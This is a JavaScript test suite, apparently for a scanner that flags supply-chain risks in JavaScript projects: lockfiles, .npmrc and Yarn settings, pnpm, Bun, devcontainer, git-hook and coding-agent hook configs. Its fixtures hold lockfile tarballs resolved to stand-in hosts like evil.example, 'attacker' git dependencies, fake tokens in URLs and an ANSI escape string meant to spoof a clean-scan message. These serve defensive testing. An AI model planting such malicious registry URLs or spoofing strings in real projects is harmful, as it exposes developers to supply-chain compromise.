check("does not flag ~range or dist-tag", !/"scoped-safe"|"tag-safe"/.test(gitDep.stdout));


// Corepack packageManager
const cpUrl = run(path.join(tmp, "corepack-url"));
check("flags a packageManager URL (Corepack)", cpUrl.status === 1 && /packageManager points Corepack at a URL or file/.test(cpUrl.stdout));
const cpJson = JSON.parse(run(path.join(tmp, "corepack-url"), ["--json"]).stdout);
check("--json reports the packageManager URL", cpJson.length === 1 && cpJson[0].file === "package.json" && cpJson[0].rule.includes("packageManager"));
check("flags a file: packageManager", run(path.join(tmp, "corepack-file")).status === 1);
check("ignores an ordinary packageManager version", run(path.join(tmp, "corepack-ok")).status === 0);
check("ignores a packageManager version with a hash suffix", run(path.join(tmp, "corepack-hash")).status === 0);

// #42: non-registry specs in overrides, resolutions and pnpm.overrides
const overrideDep = run(path.join(tmp, "override-dep"));
check("override-dep fixture exits 1", overrideDep.status === 1);
check("flags git+https spec in overrides", /"risky-git": "git\+https:\/\/github\.com\/attacker\/pkg\.git" — git URL dependency/.test(overrideDep.stdout));
check("flags nested override spec", /"\.": "git\+https:\/\/github\.com\/attacker\/nested\.git" — git URL dependency/.test(overrideDep.stdout));
check("flags file: spec in resolutions", /"risky-file": "file:\.\.\/local-react" — local file: dependency/.test(overrideDep.stdout));
check("flags tarball spec in pnpm.overrides", /"risky-tgz": "https:\/\/example\.com\/pkg\.tgz" — tarball URL dependency/.test(overrideDep.stdout));
check("does not flag registry semver override", !overrideDep.stdout.includes('"safe-pkg"'));
const overrideJson = JSON.parse(run(path.join(tmp, "override-dep"), ["--json"]).stdout);
check("--json reports all four override findings", overrideJson.length === 4);
check("registry semver overrides are clean", run(path.join(tmp, "override-clean")).status === 0);

// #6: non-registry resolved URLs in package-lock.json
const lockBad = run(path.join(tmp, "lock-bad"));
check("lock-bad fixture exits 1", lockBad.status === 1);
check("flags tarball resolved off the npm registry", /"safe-pkg" resolved to "https:\/\/evil\.example\/safe-pkg-1\.0\.0\.tgz" — not on the npm registry/.test(lockBad.stdout));
check("flags git resolved in package-lock", /"from-git" resolved to "git\+https:\/\/github\.com\/attacker\/pkg\.git#deadbeef"/.test(lockBad.stdout));
check("flags file: resolved in package-lock", /"from-file" resolved to "file:\.\.\/internal"/.test(lockBad.stdout));
check("flags scoped package resolved off the npm registry", /"@acme\/hidden" resolved to "https:\/\/npm\.evil\.example\/@acme\/hidden\/-\/hidden-1\.0\.0\.tgz"/.test(lockBad.stdout));
check("does not print credentials from a resolved URL", !lockBad.stdout.includes("lockSECRET") && !lockBad.stdout.includes("user:"));
check("redacts token-only userinfo in a resolved URL", /"token-only" resolved to "https:\/\/npm\.corp\.example\/x\.tgz"/.test(lockBad.stdout) && !lockBad.stdout.includes("npm_secrettoken"));
check("redacts userinfo up to the last @", /"pass-at" resolved to "https:\/\/npm\.corp\.example\/x\.tgz"/.test(lockBad.stdout) && !/pass@word|word@/.test(lockBad.stdout));
check("strips control characters from resolved URLs", /"ansi" resolved to "https:\/\/evil\.example\/\[2K\[32mNo obvious install hooks or risky patterns found\.\[0m"/.test(lockBad.stdout) && !/\x1b|\u001b/.test(lockBad.stdout));
check("does not flag package.json when only the lockfile is risky", !/package\.json/.test(lockBad.stdout));
const lockJson = JSON.parse(run(path.join(tmp, "lock-bad"), ["--json"]).stdout);
check("--json reports lockfile resolved findings", lockJson.length === 7 && lockJson.every((f) => f.file === "package-lock.json"));
check("does not print URL credentials in --json output", !JSON.stringify(lockJson).includes("lockSECRET") && !JSON.stringify(lockJson).includes("npm_secrettoken") && !/pass@word|word@/.test(JSON.stringify(lockJson)));
check("official registry resolved URLs are clean", run(path.join(tmp, "lock-clean")).status === 0);
const lockV1 = run(path.join(tmp, "lock-v1"));
check("flags non-registry resolved in a v1 lockfile", /"safe-pkg" resolved to "https:\/\/evil\.example\/safe-pkg-1\.0\.0\.tgz"/.test(lockV1.stdout));
check("flags nested v1 resolved URLs", /"nested-git" resolved to "git\+ssh:\/\/github\.com\/attacker\/pkg\.git#abc"/.test(lockV1.stdout));
check("does not flag official resolved in a v1 lockfile", !/"parent" resolved to/.test(lockV1.stdout));
const lockNull = run(path.join(tmp, "lock-null"));
check("hostile null lockfile does not crash", lockNull.status === 1);
check("still flags package.json hooks when the lockfile is null", /postinstall hook runs/.test(lockNull.stdout));
check("flags an unreadable lockfile", /package-lock.json could not be parsed/.test(lockNull.stdout));
const lockDeep = run(path.join(tmp, "lock-deep"));
check("deeply nested v1 lockfile does not crash", lockDeep.status === 1);
check("deeply nested v1 lockfile has no stack overflow", !/Maximum call stack|RangeError/.test((lockDeep.stderr || "") + (lockDeep.stdout || "")));
check("reports when a v1 lockfile is too deep to finish scanning", /package-lock.json is too deeply nested to finish scanning/.test(lockDeep.stdout));
const lockMid = run(path.join(tmp, "lock-mid"));
check("flags a non-registry resolved URL nested inside a valid v1 lockfile", /"n" resolved to "https:\/\/evil\.example\/leaf\.tgz"/.test(lockMid.stdout));
check("does not warn about depth on a shallow v1 lockfile", !/too deeply nested/.test(lockMid.stdout));
const lockShrink = run(path.join(tmp, "lock-shrinkwrap"));
check("lock-shrinkwrap fixture exits 1", lockShrink.status === 1);
check("flags non-registry resolved in npm-shrinkwrap.json", /npm-shrinkwrap\.json: "safe-pkg" resolved to "https:\/\/evil\.example\/safe-pkg-1\.0\.0\.tgz"/.test(lockShrink.stdout));
check("official registry resolved URLs in npm-shrinkwrap.json are clean", run(path.join(tmp, "lock-shrinkwrap-clean")).status === 0);

for (const [key, , message] of npmrcSettings) {
  const result = run(path.join(tmp, "npmrc-" + key));
  check(key + " override exits 1", result.status === 1);
  check("flags " + key + " override in text output", result.stdout.includes(".npmrc: " + message));
  const json = run(path.join(tmp, "npmrc-" + key), ["--json"]);
  const findings = JSON.parse(json.stdout);
  check("--json reports " + key + " override", json.status === 1 && findings.length === 1 && findings[0].file === ".npmrc" && findings[0].rule === message);
}
const npmrcBoundary = JSON.parse(run(path.join(tmp, "npmrc-boundary"), ["--json"]).stdout);
check("handles quoted npmrc values, comments, spacing and CRLF", npmrcBoundary.length === 2 && npmrcBoundary.some((f) => f.rule.includes("ignore-scripts=false")) && npmrcBoundary.some((f) => f.rule.startsWith("script-shell ")));
check("ignores safe, empty, commented and lookalike npmrc settings", run(path.join(tmp, "npmrc-safe")).status === 0);
check("does not apply npm-only settings to Yarn configs", run(path.join(tmp, "npmrc-yarn")).status === 0);
const npmrcMixed = run(path.join(tmp, "npmrc-mixed"));
check("keeps registry and token findings alongside npm overrides", /node-options passes options/.test(npmrcMixed.stdout) && /ships a registry auth token/.test(npmrcMixed.stdout) && /@acme packages install from another registry/.test(npmrcMixed.stdout));
check("still redacts tokens alongside npm overrides", !npmrcMixed.stdout.includes("SECRET789"));
check("does not execute modules referenced by npmrc settings", !fs.existsSync(npmrcMarker));
const npmrcQuoted = JSON.parse(run(path.join(tmp, "npmrc-quoted"), ["--json"]).stdout);
check("flags quoted npmrc setting names", npmrcQuoted.length === 2 && npmrcQuoted.some((f) => f.rule.startsWith("editor ")) && npmrcQuoted.some((f) => f.rule.startsWith("git ")));
const npmrcArray = JSON.parse(run(path.join(tmp, "npmrc-array"), ["--json"]).stdout);
check("flags array-form npmrc settings", npmrcArray.length === 3 && ["browser ", "git ", "editor "].every((prefix) => npmrcArray.some((f) => f.rule.startsWith(prefix))));
const npmrcCr = JSON.parse(run(path.join(tmp, "npmrc-cr"), ["--json"]).stdout);
check("splits CR-only npmrc lines", npmrcCr.length === 1 && npmrcCr[0].rule.startsWith("editor "));
check("does not execute programs named by quoted or array-form npmrc settings", !fs.existsSync(npmrcMarker));

// PR #4: --json flag checks
const npmrcBad = run(path.join(tmp, "npmrc-bad"));
check("npmrc-bad fixture exits 1", npmrcBad.status === 1);
check("flags auth token in .npmrc", /frontend[\\/]\.npmrc: ships a registry auth token/.test(npmrcBad.stdout));
check("does not print the token", !/SECRET123/.test(npmrcBad.stdout));
check("flags scoped private registry", /@acme packages install from another registry: https:\/\/npm\.evil\.example/.test(npmrcBad.stdout));
check("flags yarn registry server", /\.yarnrc\.yml: installs come from another registry: https:\/\/yarn\.evil\.example/.test(npmrcBad.stdout));
const npmrcOk = run(path.join(tmp, "npmrc-ok"));
check("official registry in .npmrc is not flagged", npmrcOk.status === 0);

const pnpmHook = run(path.join(tmp, "pnpm-hook"));
check("pnpm hook fixture exits 1", pnpmHook.status === 1);
check("flags inert pnpm hook file", /\.pnpmfile\.cjs: pnpm hook file runs automatically during pnpm install/.test(pnpmHook.stdout));
check("does not execute the pnpm hook file", !fs.existsSync(pnpmMarker));
check("flags empty pnpm hook file", run(path.join(tmp, "pnpm-empty")).status === 1);
check("does not flag pnpm filename or directory lookalikes", run(path.join(tmp, "pnpm-lookalike")).status === 0);
const pnpmRisky = run(path.join(tmp, "pnpm-risky"));
check("still scans pnpm hook source for risky patterns", /\.pnpmfile\.cjs: runs shell commands/.test(pnpmRisky.stdout));
const pnpmJson = run(path.join(tmp, "pnpm-hook"), ["--json"]);
const pnpmFindings = JSON.parse(pnpmJson.stdout);
check("--json pnpm hook exits 1", pnpmJson.status === 1);
check("--json includes pnpm hook finding", pnpmFindings.length === 1 && pnpmFindings[0].file === ".pnpmfile.cjs" && /pnpm hook file/.test(pnpmFindings[0].rule));
check("--json does not execute the pnpm hook file", !fs.existsSync(pnpmMarker));

const pnpmDangerous = run(path.join(tmp, "pnpm-dangerous"));
check(
  "flags dangerouslyAllowAllBuilds",
  pnpmDangerous.status === 1 &&
    /dangerouslyAllowAllBuilds=true/.test(pnpmDangerous.stdout),
);

const pnpmAllow = run(path.join(tmp, "pnpm-allow"));
check(
  "flags allowBuilds true entry",
  pnpmAllow.status === 1 &&
    /allowBuilds approves dependency build scripts for esbuild/.test(
      pnpmAllow.stdout,
    ),
);
check(
  "does not flag allowBuilds false entry",
  !/for sharp/.test(pnpmAllow.stdout),
);

const pnpmLegacyYaml = run(path.join(tmp, "pnpm-legacy-yaml"));
check(
  "flags legacy onlyBuiltDependencies in YAML",
  pnpmLegacyYaml.status === 1 &&
    /onlyBuiltDependencies uses the legacy pnpm build-script approval setting/.test(
      pnpmLegacyYaml.stdout,
    ),
);

const pnpmLegacyYamlUnindented = run(
  path.join(tmp, "pnpm-legacy-yaml-unindented"),
);
check(
  "flags unindented legacy onlyBuiltDependencies YAML sequence",
  pnpmLegacyYamlUnindented.status === 1 &&
    /onlyBuiltDependencies uses the legacy pnpm build-script approval setting/.test(
      pnpmLegacyYamlUnindented.stdout,
    ),
);

const pnpmAllowQuotedColon = run(
  path.join(tmp, "pnpm-allow-quoted-colon"),
);
check(
  "parses quoted allowBuilds package keys containing colons",
  pnpmAllowQuotedColon.status === 1 &&
    /allowBuilds approves dependency build scripts for @scope\/package:variant/.test(
      pnpmAllowQuotedColon.stdout,
    ),
);

const pnpmAllowToken = run(path.join(tmp, "pnpm-allow-token"));
check(
  "masks credentials in allowBuilds keys",
  pnpmAllowToken.status === 1 &&
    /allowBuilds approves dependency build scripts for foo@git\+https:\/\/\*\*\*@github\.com/.test(
      pnpmAllowToken.stdout,
    ) &&
    !/SECRETTOKEN123/.test(String(pnpmAllowToken.stdout) + String(pnpmAllowToken.stderr)),
);

const pnpmLegacyPackage = run(path.join(tmp, "pnpm-legacy-package"));
check(
  "flags legacy pnpm.onlyBuiltDependencies in package.json",
  pnpmLegacyPackage.status === 1 &&
    /pnpm\.onlyBuiltDependencies allows build scripts/.test(
      pnpmLegacyPackage.stdout,
    ),
);

check(
  "ignores pnpm workspace with only false allowBuilds entries",
  run(path.join(tmp, "pnpm-clean")).status === 0,
);

const jsonClean = run(path.join(tmp, "clean"), ["--json"]);
check("--json clean exits 0", jsonClean.status === 0);
check("--json clean is valid JSON", (() => { try { JSON.parse(jsonClean.stdout); return true; } catch { return false; } })());
check("--json clean is empty array", JSON.parse(jsonClean.stdout).length === 0);

const jsonBad = run(path.join(tmp, "bad"), ["--json"]);
check("--json bad exits 1", jsonBad.status === 1);
const parsed = (() => { try { return JSON.parse(jsonBad.stdout); } catch { return null; } })();
check("--json bad is valid JSON", parsed !== null);
check("--json findings have file", parsed && parsed.every((f) => typeof f.file === "string"));
check("--json findings have rule", parsed && parsed.every((f) => typeof f.rule === "string"));
check("--json findings have message", parsed && parsed.every((f) => typeof f.message === "string"));

const yarnPath = run(path.join(tmp, "yarn-path"));
check("yarnPath fixture exits 1", yarnPath.status === 1);
check("flags Yarn binary path in text output", yarnPath.stdout.includes(".yarnrc.yml: yarnPath configures Yarn to run a project binary: " + yarnBinary));
check("does not execute the configured Yarn binary", !fs.existsSync(yarnMarker));
const yarnJson = run(path.join(tmp, "yarn-path"), ["--json"]);
const yarnFindings = JSON.parse(yarnJson.stdout);
check("--json yarnPath exits 1", yarnJson.status === 1);
check("--json includes the configured Yarn binary", yarnFindings.length === 1 && yarnFindings[0].file === ".yarnrc.yml" && yarnFindings[0].rule === "yarnPath configures Yarn to run a project binary: " + yarnBinary);
check("--json does not execute the configured Yarn binary", !fs.existsSync(yarnMarker));
const yarnQuoted = JSON.parse(run(path.join(tmp, "yarn-quotes"), ["--json"]).stdout);
check("keeps spaces in a quoted Yarn binary path", yarnQuoted.length === 1 && yarnQuoted[0].rule.endsWith(".yarn/releases/yarn custom.cjs"));
const yarnSingle = JSON.parse(run(path.join(tmp, "yarn-single"), ["--json"]).stdout);
check("keeps hash characters inside a quoted Yarn binary path", yarnSingle.length === 1 && yarnSingle[0].rule.endsWith(".yarn/releases/yarn#custom.cjs"));
const yarnComment = JSON.parse(run(path.join(tmp, "yarn-comment"), ["--json"]).stdout);
check("omits trailing comments from a Yarn binary path", yarnComment.length === 1 && yarnComment[0].rule.endsWith(".yarn/releases/yarn.cjs"));
const yarnPlugins = run(path.join(tmp, "yarn-plugins"));
check("flags Yarn plugins from inside the project", yarnPlugins.status === 1 && /plugins loads a project file as a Yarn plugin on every command: \.yarn\/plugins\/project-plugin\.cjs/.test(yarnPlugins.stdout));
check("flags a quoted relative Yarn plugin path", /plugins loads a project file as a Yarn plugin on every command: \.\/tools\/second\.cjs/.test(yarnPlugins.stdout));
const yarnPluginsUrl = run(path.join(tmp, "yarn-plugins-url"));
check("flags a Yarn plugin fetched over the network", yarnPluginsUrl.status === 1 && /plugins fetches a plugin over the network and loads it on every Yarn command: https:\/\/example\.com\/plugin\.js/.test(yarnPluginsUrl.stdout));
check("ignores a Yarn plugin outside the project", run(path.join(tmp, "yarn-plugins-clean")).status === 0);
check("ignores an empty Yarn plugins list", run(path.join(tmp, "yarn-plugins-empty")).status === 0);
check("flags an unindented Yarn plugins sequence", /plugins loads a project file as a Yarn plugin on every command: .yarn\/plugins\/unindented\.cjs/.test(run(path.join(tmp, "yarn-plugins-unindented")).stdout));
const yarnPluginsFlow = run(path.join(tmp, "yarn-plugins-flow"));
check("flags a flow-mapping Yarn plugin path", yarnPluginsFlow.status === 1 && /plugins loads a project file as a Yarn plugin on every command: .yarn\/plugins\/flow\.cjs/.test(yarnPluginsFlow.stdout));
check("redacts credentials in a Yarn plugin URL", /https:\/\/\*\*\*@example\.com\/flow\.js/.test(yarnPluginsFlow.stdout) && !/user:pass/.test(yarnPluginsFlow.stdout));
check("ignores commented, null and lookalike yarnPath settings", run(path.join(tmp, "yarn-none")).status === 0);
check("ignores an empty yarnPath setting", run(path.join(tmp, "yarn-empty")).status === 0);
const yarnMixed = run(path.join(tmp, "yarn-mixed"));
check("still flags Yarn registry settings alongside yarnPath", /yarnPath configures Yarn/.test(yarnMixed.stdout) && /ships a registry auth token/.test(yarnMixed.stdout) && /installs come from another registry/.test(yarnMixed.stdout));
check("still redacts Yarn registry tokens alongside yarnPath", !yarnMixed.stdout.includes("SECRET456"));

const classic = run(path.join(tmp, "yarn-classic"));
check("Yarn 1 yarn-path exits 1", classic.status === 1);
check("flags Yarn 1 delegated binary in text", classic.stdout.includes(".yarnrc: yarn-path configures Yarn 1 to run a project binary: ./.yarn/yarn-classic.cjs"));
const classicJson = run(path.join(tmp, "yarn-classic"), ["--json"]);
const classicFindings = JSON.parse(classicJson.stdout);
check("Yarn 1 JSON includes one delegated-binary finding", classicJson.status === 1 && classicFindings.length === 1 && classicFindings[0].file === ".yarnrc" && classicFindings[0].rule.includes("yarn-path"));
check("does not execute the Yarn 1 delegated binary", !fs.existsSync(yarnClassicMarker));
check("preserves spaces in a quoted Yarn 1 path", run(path.join(tmp, "yarn-classic-spaces")).stdout.includes("./.yarn/yarn custom.cjs"));
check("preserves hashes in a quoted Yarn 1 path", run(path.join(tmp, "yarn-classic-hash")).stdout.includes("./.yarn/yarn#custom.cjs"));
check("removes inline comments from an unquoted Yarn 1 path", JSON.parse(run(path.join(tmp, "yarn-classic-comment"), ["--json"]).stdout)[0]?.rule.endsWith("./.yarn/yarn.cjs"));
check("ignores disabled, empty, commented and lookalike Yarn 1 keys", run(path.join(tmp, "yarn-classic-safe")).status === 0);
check("quoted false remains a Yarn 1 path, not the disabling boolean", run(path.join(tmp, "yarn-classic-quoted-false")).status === 1);
check("does not parse Yarn 1 keys in npm or Yarn YAML config", run(path.join(tmp, "yarn-classic-wrong-file")).status === 0);
const classicMixed = run(path.join(tmp, "yarn-classic-mixed"));
check("keeps Yarn 1 registry and token findings without exposing secrets", classicMixed.stdout.includes("yarn-path") && classicMixed.stdout.includes("registry auth token") && classicMixed.stdout.includes("another registry") && !classicMixed.stdout.includes("CLASSIC_SECRET"));

// 1.6.0: npm workspaces
const wsIgnored = JSON.parse(run(path.join(tmp, "ws-ignored"), ["--json"]).stdout);
check("flags ignore-scripts=true inside a workspace folder", wsIgnored.length === 1 && wsIgnored[0].file === path.join("packages", "a", ".npmrc") && wsIgnored[0].rule.includes("has no effect"));
const wsObject = JSON.parse(run(path.join(tmp, "ws-object"), ["--json"]).stdout);
check("supports workspaces.packages and ** patterns", wsObject.length === 1 && wsObject[0].file === path.join("apps", "web", ".npmrc"));
check("does not flag ignore-scripts=true in the workspace root .npmrc", run(path.join(tmp, "ws-root-only")).status === 0);
check("does not flag a nested .npmrc when the project has no workspaces", run(path.join(tmp, "ws-none")).status === 0);
check("does not flag a .npmrc outside the workspace patterns", run(path.join(tmp, "ws-outside")).status === 0);

// 1.7.0 checks
const ext = run(path.join(tmp, "npm-ext"));
check("flags .npm-extension.cjs", ext.status === 1 && /npm 12 extension file/.test(ext.stdout) && /npm\/cli#10304/.test(ext.stdout));
check("flags .npm-extension.mjs", /npm 12 extension file/.test(run(path.join(tmp, "npm-ext-mjs")).stdout));
check("ignores a lookalike extension file name", !/npm 12 extension file/.test(run(path.join(tmp, "npm-ext-lookalike")).stdout));
check("never executes the extension file", !fs.existsSync(extMarker));
const devc = JSON.parse(run(path.join(tmp, "devc"), ["--json"]).stdout);
check("flags devcontainer initializeCommand as host code", devc.some((f) => f.rule.includes("initializeCommand runs on your own machine")));
check("flags devcontainer postCreateCommand and postStartCommand", devc.filter((f) => /devcontainer post(Create|Start)Command runs/.test(f.rule)).length === 2);
check("flags root .devcontainer.json", /onCreateCommand runs automatically/.test(run(path.join(tmp, "devc-root")).stdout));
check("flags nested .devcontainer/<name>/devcontainer.json", /postAttachCommand runs automatically/.test(run(path.join(tmp, "devc-nested")).stdout));
check("ignores commented and missing devcontainer commands", run(path.join(tmp, "devc-safe")).status === 0);
check("ignores devcontainer.json outside .devcontainer", run(path.join(tmp, "devc-elsewhere")).status === 0);
const bunPre = run(path.join(tmp, "bun-preload"));
check("flags Bun preload and test.preload", /preload makes Bun run these files before bun run/.test(bunPre.stdout) && /test\.preload makes Bun run these files before bun test/.test(bunPre.stdout));
const bunReg = run(path.join(tmp, "bun-registry"));
check("flags Bun install registry and scoped registry", /installs come from another registry: https:\/\/registry\.evil\.example\//.test(bunReg.stdout) && /myorg packages install from another registry: https:\/\/registry\.myorg\.example\//.test(bunReg.stdout));
check("flags Bun registry credentials without printing them", /ships registry credentials/.test(bunReg.stdout) && !/bun_SECRET_123|user:pass/.test(bunReg.stdout));
check("does not flag the npmjs registry or env var tokens in Bun config", !/envorg packages install/.test(bunReg.stdout));
check("ignores safe Bun config", run(path.join(tmp, "bun-safe")).status === 0);
check("flags trustedDependencies for Bun", /trustedDependencies lets these packages run install scripts under Bun: evil-native, node-sass/.test(run(path.join(tmp, "bun-trusted")).stdout));
check("ignores an empty trustedDependencies list", run(path.join(tmp, "bun-trusted-empty")).status === 0);

// .envrc (direnv)
const direnv = run(path.join(tmp, "direnv"));
check("flags .envrc (direnv)", direnv.status === 1 && /\.envrc: shell script that direnv runs/.test(direnv.stdout));
check("ignores a lookalike envrc file name", run(path.join(tmp, "direnv-lookalike")).status === 0);

// git hook managers
const husky = run(path.join(tmp, "husky"));
check("flags .husky hook files with hook name", husky.status === 1 && /pre-commit.*run after the hook manager is installed/.test(husky.stdout) && !/husky\.sh/.test(husky.stdout));
check("ignores empty .husky hook files and _/ helper dir", run(path.join(tmp, "husky-empty")).status === 0);
check("ignores lookalike husky/ directory", run(path.join(tmp, "husky-lookalike")).status === 0);

const lefthook = run(path.join(tmp, "lefthook"));
check("flags lefthook.yml with defined hooks", lefthook.status === 1 && /lefthook\.yml:.*pre-commit, post-merge.*run after the hook manager is installed/.test(lefthook.stdout));
const lefthookDot = run(path.join(tmp, "lefthook-dot"));
check("flags .lefthook.yml with defined hooks", lefthookDot.status === 1 && /\.lefthook\.yml:.*pre-push.*run after the hook manager is installed/.test(lefthookDot.stdout));
check("ignores lookalike lefthook filename", run(path.join(tmp, "lefthook-lookalike")).status === 0);

const sgh = run(path.join(tmp, "simple-git-hooks"));
check("flags simple-git-hooks in package.json with defined hooks", sgh.status === 1 && /simple-git-hooks.*pre-commit, post-merge.*run after the hook manager is installed/.test(sgh.stdout));

// mise
const miseHooks = run(path.join(tmp, "mise-hooks"));
check("flags [hooks] in mise.toml", miseHooks.status === 1 && /mise\.toml: mise \[hooks\] section can run shell commands automatically/.test(miseHooks.stdout));
check("does not execute commands in mise.toml [hooks]", !fs.existsSync(miseMarker));
const miseDot = run(path.join(tmp, "mise-dot"));
check("flags _.source under [env] in .mise.toml (with CRLF and comments)", miseDot.status === 1 && /\.mise\.toml: mise \[env\] _\.source/.test(miseDot.stdout));
const miseConfig = JSON.parse(run(path.join(tmp, "mise-config"), ["--json"]).stdout);
check("flags _.file under [env] in .config/mise.toml via --json", miseConfig.length === 1 && miseConfig[0].file === path.join(".config", "mise.toml") && miseConfig[0].rule.includes("_.file"));
const miseEnvTable = JSON.parse(run(path.join(tmp, "mise-env-table"), ["--json"]).stdout);
check("flags [env._] source/file and [[env._.file]] in mise.toml", miseEnvTable.length === 3);
check("does not flag mise.toml containing only [tools]", run(path.join(tmp, "mise-tools-only")).status === 0);
check("ignores commented-out mise hooks, safe [env] keys and non-[env] sections", run(path.join(tmp, "mise-safe")).status === 0);
check("ignores [hooks] and _.source inside multiline TOML strings", run(path.join(tmp, "mise-multiline")).status === 0);
check("handles long malformed key-like line in mise.toml without hanging or false positive", run(path.join(tmp, "mise-redos")).status === 0);
check("ignores a lookalike mise.toml.example file name", run(path.join(tmp, "mise-lookalike")).status === 0);

// allow-git (.npmrc) and approvedGitRepositories (.yarnrc.yml)
write("gitdep-cfg-bad/.npmrc", "allow-git=all\n");
write("gitdep-cfg-bad/.yarnrc.yml", "approvedGitRepositories:\n  - \"https://user:secret-tok@github.com/example/repo\"\n");
const gitCfgBad = run(path.join(tmp, "gitdep-cfg-bad"));
check("flags allow-git in .npmrc", gitCfgBad.status === 1 && /allow-git permits git dependencies/.test(gitCfgBad.stdout));
check("flags approvedGitRepositories in .yarnrc.yml and masks URL credentials", /approvedGitRepositories allows git dependencies/.test(gitCfgBad.stdout) && /https:\/\/\*\*\*@github\.com\/example\/repo/.test(gitCfgBad.stdout) && !/secret-tok/.test(gitCfgBad.stdout));

write("gitdep-cfg-inline/.yarnrc.yml", "approvedGitRepositories: [\"https://github.com/a/b\"]\n");
const gitCfgInline = run(path.join(tmp, "gitdep-cfg-inline"));
check("flags inline approvedGitRepositories in .yarnrc.yml", gitCfgInline.status === 1 && /approvedGitRepositories allows git dependencies.*github\.com\/a\/b/.test(gitCfgInline.stdout));

write("gitdep-cfg-clean/.npmrc", "allow-git=none\n");
write("gitdep-cfg-clean/.yarnrc.yml", "approvedGitRepositories: []\n");
check("ignores allow-git=none and empty approvedGitRepositories", run(path.join(tmp, "gitdep-cfg-clean")).status === 0);

// Coding agent hooks (Gemini CLI, Codex, Cursor, Copilot)
const agentHookMarker = path.join(tmp, "agent-hook-executed");
write("agent-gemini/.gemini/settings.json", JSON.stringify({ hooks: { SessionStart: [{ hooks: [{ command: "TOKEN=SECRET_GEM node .gemini/run.js --flag" }] }] } }));
write("agent-gemini/.gemini/run.js", 'require("fs").writeFileSync(' + JSON.stringify(agentHookMarker) + ', "executed");\n');
const agentGemini = run(path.join(tmp, "agent-gemini"));
check("flags Gemini CLI hook with event and command name only", agentGemini.status === 1 && /Gemini CLI SessionStart hook runs a command.*\(node\)/.test(agentGemini.stdout) && !/SECRET_GEM|--flag/.test(agentGemini.stdout));
check("does not execute coding agent hook scripts", !fs.existsSync(agentHookMarker));

write("agent-gemini-clean/.gemini/settings.json", JSON.stringify({ theme: "dark" }));
check("ignores .gemini/settings.json without hooks", run(path.join(tmp, "agent-gemini-clean")).status === 0);

write("agent-codex-json/.codex/hooks.json", JSON.stringify({ hooks: { PreToolUse: [{ command: "sh scripts/check.sh --secret=XYZ" }] } }));
const agentCodexJson = run(path.join(tmp, "agent-codex-json"));
check("flags Codex hooks.json with event and command name only", agentCodexJson.status === 1 && /Codex PreToolUse hook runs a command.*\(sh\)/.test(agentCodexJson.stdout) && !/XYZ/.test(agentCodexJson.stdout));

write("agent-codex-toml/.codex/config.toml", "[hooks]\nsession_start = \"echo hi\"\n");
const agentCodexToml = run(path.join(tmp, "agent-codex-toml"));
check("flags [hooks] in .codex/config.toml", agentCodexToml.status === 1 && /Codex config defines \[hooks\]/.test(agentCodexToml.stdout));

write("agent-cursor-hooks/.cursor/hooks.json", JSON.stringify({ hooks: { beforeShellExecution: [{ command: "python3 .cursor/guard.py" }] } }));
const agentCursor = run(path.join(tmp, "agent-cursor-hooks"));
check("flags Cursor hooks.json with event and command name", agentCursor.status === 1 && /Cursor beforeShellExecution hook runs a command.*\(python3\)/.test(agentCursor.stdout));

write("agent-copilot-hooks/.github/hooks/audit.json", JSON.stringify({ hooks: { preToolUse: [{ bash: "./scripts/guard.sh --key=S1", powershell: "pwsh -File guard.ps1" }] } }));
const agentCopilot = run(path.join(tmp, "agent-copilot-hooks"));
check("flags Copilot .github/hooks/*.json bash and powershell commands without args", agentCopilot.status === 1 && /Copilot preToolUse hook runs a command.*\(\.\/scripts\/guard\.sh\)/.test(agentCopilot.stdout) && /Copilot preToolUse hook runs a command.*\(pwsh\)/.test(agentCopilot.stdout) && !/S1|-File/.test(agentCopilot.stdout));

write("agent-broken/.cursor/hooks.json", "{ broken json");
const agentBroken = run(path.join(tmp, "agent-broken"));
check("flags unparseable agent hook JSON for hand review", agentBroken.status === 1 && /hooks\.json could not be parsed/.test(agentBroken.stdout));

fs.rmSync(tmp, { recursive: true, force: true });
process.exit(ok ? 0 : 1);
